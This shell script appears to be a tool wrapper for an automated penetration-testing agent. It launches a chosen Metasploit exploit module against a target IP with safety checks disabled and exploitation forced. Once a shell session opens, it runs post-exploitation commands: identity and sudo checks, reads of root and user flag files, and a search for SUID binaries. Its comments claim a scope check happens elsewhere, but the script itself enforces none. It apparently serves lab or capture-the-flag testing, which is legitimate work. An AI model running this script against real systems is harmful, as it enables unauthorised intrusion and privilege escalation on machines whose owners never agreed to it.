#!/bin/sh
# Run ONE Metasploit module against an in-scope target, non-interactively, and prove
# code execution by running read-only commands on any session that opens.
#
# Uses BIND payloads by default (the agent connects TO the target's shell, which works
# even when a reverse callback can't cross a NAT boundary). The agent only ever calls
# this with a module+payload from its curated map, against a target the sandbox already
# checked against scope.
#
# Usage: msf-run <target-ip> <exploit/module> [payload] [lport]
set -u
target="$1"
module="$2"
payload="${3:-}"
lport="${4:-4444}"

lhost=$(ip route get "$target" 2>/dev/null | grep -oE 'src [0-9.]+' | awk '{print $2}')
[ -z "$lhost" ] && lhost=$(hostname -I 2>/dev/null | awk '{print $1}')
echo "[msf-run] module=$module payload=$payload target=$target lhost=$lhost lport=$lport"

pcmd=""
[ -n "$payload" ] && pcmd="set PAYLOAD $payload;"

# AutoCheck/ForceExploit matter for modules that ship a check (harmless warnings on
# ones that don't). run -z backgrounds the session; sessions -c runs a command on the
# command shell (lowercase -c == shell; -C would be Meterpreter-only). Then clean up.
msfconsole -q -x "\
use $module; \
set RHOSTS $target; \
set LHOST $lhost; \
set LPORT $lport; \
set ConnectTimeout 15; \
$pcmd \
set AutoCheck false; \
set ForceExploit true; \
run -z; \
sleep 14; \
sessions -l; \
sessions -c 'id; uname -a; hostname; whoami'; \
sleep 3; \
sessions -c 'echo ===SUDO===; sudo -n -l 2>/dev/null; echo ===FLAGS===; cat /root/root.txt /root/proof.txt /root/flag.txt /home/*/user.txt /home/*/local.txt /home/*/flag.txt 2>/dev/null; echo ===SUID===; find / -perm -4000 -type f 2>/dev/null | head -25'; \
sleep 5; \
sessions -K; \
exit -y" 2>&1
